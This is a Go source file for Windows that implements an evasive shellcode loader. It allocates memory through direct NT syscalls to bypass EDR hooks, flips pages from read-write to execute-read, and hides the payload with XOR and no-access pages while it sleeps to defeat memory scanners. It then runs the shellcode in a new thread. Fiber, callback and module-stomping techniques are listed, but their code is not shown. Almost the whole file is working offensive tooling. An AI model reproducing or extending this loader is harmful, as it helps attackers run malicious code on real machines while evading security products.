//go:build windows

// Package runner implements shellcode execution techniques with advanced evasion.
// All memory operations use direct NT syscalls via winsys.DoSyscall to bypass
// EDR userland hooks. Memory is staged RW→RX (never RWX) before execution.
package runner

import (
	"crypto/rand"
	"fmt"
	"go-run/internal/winsys"
	"time"
	"unsafe"
)

// Technique selects the shellcode execution method.
type Technique int

const (
	TechThread   Technique = iota // NtCreateThreadEx (default)
	TechFiber                     // ConvertThreadToFiber + CreateFiber + SwitchToFiber
	TechCallback                  // EnumSystemLocalesA callback
	TechStomp                     // Overwrite a loaded module's .text section
)

const (
	memCommitReserve = uintptr(0x3000) // MEM_COMMIT | MEM_RESERVE
	memRelease       = uintptr(0x8000)
	pageReadWrite    = uintptr(0x04)
	pageExecuteRead  = uintptr(0x20)
	pageNoaccess     = uintptr(0x01)
)

// Run executes shellcode using the specified technique.
//   sc        — raw shellcode bytes (zeroed in-place after copy to target memory)
//   tech      — execution technique
//   sleepSecs — if >0: XOR-encrypt shellcode memory + PAGE_NOACCESS for this many
//               seconds before executing (Ekko-style pre-execution obfuscation,
//               defeats time-of-write memory scans)
func Run(sc []byte, tech Technique, sleepSecs int) error {
	switch tech {
	case TechThread:
		return runThread(sc, sleepSecs)
	case TechFiber:
		return runFiber(sc)
	case TechCallback:
		return runCallback(sc)
	case TechStomp:
		return runStomp(sc)
	default:
		return fmt.Errorf("unknown technique %d", tech)
	}
}

// allocRW allocates len(sc) bytes as PAGE_READWRITE via NtAllocateVirtualMemory
// (direct syscall), copies sc into the allocation, then zeros the source slice.
func allocRW(sc []byte) (addr uintptr, err error) {
	size := uintptr(len(sc))
	st := winsys.DoSyscall(winsys.SSNNtAllocateVirtualMemory,
		^uintptr(0), // NtCurrentProcess
		uintptr(unsafe.Pointer(&addr)),
		0,
		uintptr(unsafe.Pointer(&size)),
		memCommitReserve,
		pageReadWrite,
		0, 0, 0, 0, 0)
	if st != 0 || addr == 0 {
		return 0, fmt.Errorf("NtAllocateVirtualMemory: 0x%08x", st)
	}
	dst := (*[1 << 30]byte)(unsafe.Pointer(addr))
	copy(dst[:len(sc)], sc)
	zero(sc) // wipe source immediately after copy
	return addr, nil
}

// makeRX transitions addr..addr+size from PAGE_READWRITE to PAGE_EXECUTE_READ.
func makeRX(addr, size uintptr) error {
	var old uint32
	base := addr
	st := winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
		^uintptr(0), uintptr(unsafe.Pointer(&base)), uintptr(unsafe.Pointer(&size)),
		pageExecuteRead, uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)
	if st != 0 {
		return fmt.Errorf("NtProtectVirtualMemory RX: 0x%08x", st)
	}
	return nil
}

// sleepObfuscate implements Ekko-style pre-execution sleep obfuscation:
//  1. XOR-encrypt the shellcode region in-place with a random single-byte mask
//  2. Change the region to PAGE_NOACCESS (memory scanners can't read it)
//  3. Sleep for sleepSecs seconds
//  4. Restore to PAGE_READWRITE
//  5. XOR-decrypt
//
// After returning, the region is back to RW with plaintext shellcode.
// Caller is responsible for transitioning to RX before execution.
func sleepObfuscate(addr uintptr, size uintptr, sleepSecs int) {
	var mask [1]byte
	rand.Read(mask[:])
	m := mask[0]

	// XOR-encrypt in-place
	buf := (*[1 << 30]byte)(unsafe.Pointer(addr))
	for i := uintptr(0); i < size; i++ {
		buf[i] ^= m
	}

	// PAGE_NOACCESS — completely inaccessible to scanners
	var old uint32
	base := addr
	sz := size
	winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
		^uintptr(0), uintptr(unsafe.Pointer(&base)), uintptr(unsafe.Pointer(&sz)),
		pageNoaccess, uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)

	time.Sleep(time.Duration(sleepSecs) * time.Second)

	// Restore to PAGE_READWRITE
	base, sz = addr, size
	winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
		^uintptr(0), uintptr(unsafe.Pointer(&base)), uintptr(unsafe.Pointer(&sz)),
		pageReadWrite, uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)

	// XOR-decrypt
	for i := uintptr(0); i < size; i++ {
		buf[i] ^= m
	}
}

// execThread creates a thread at addr in the current process via NtCreateThreadEx
// (direct syscall) and waits for it to complete via NtWaitForSingleObject.
func execThread(addr uintptr) error {
	var thread uintptr
	st := winsys.DoSyscall(winsys.SSNNtCreateThreadEx,
		uintptr(unsafe.Pointer(&thread)),
		0x1FFFFF, // THREAD_ALL_ACCESS
		0,
		^uintptr(0), // NtCurrentProcess
		addr,        // StartRoutine
		0,           // Argument
		0,           // CreateFlags — start running immediately
		0, 0, 0, 0)
	if st != 0 || thread == 0 {
		return fmt.Errorf("NtCreateThreadEx: 0x%08x", st)
	}
	// Wait indefinitely (shellcode exits → thread exits)
	winsys.DoSyscall(winsys.SSNNtWaitForSingleObject,
		thread, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
	winsys.DoSyscall(winsys.SSNNtClose, thread, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
	return nil
}

// zero wipes a byte slice.
func zero(b []byte) {
	for i := range b {
		b[i] = 0
	}
}
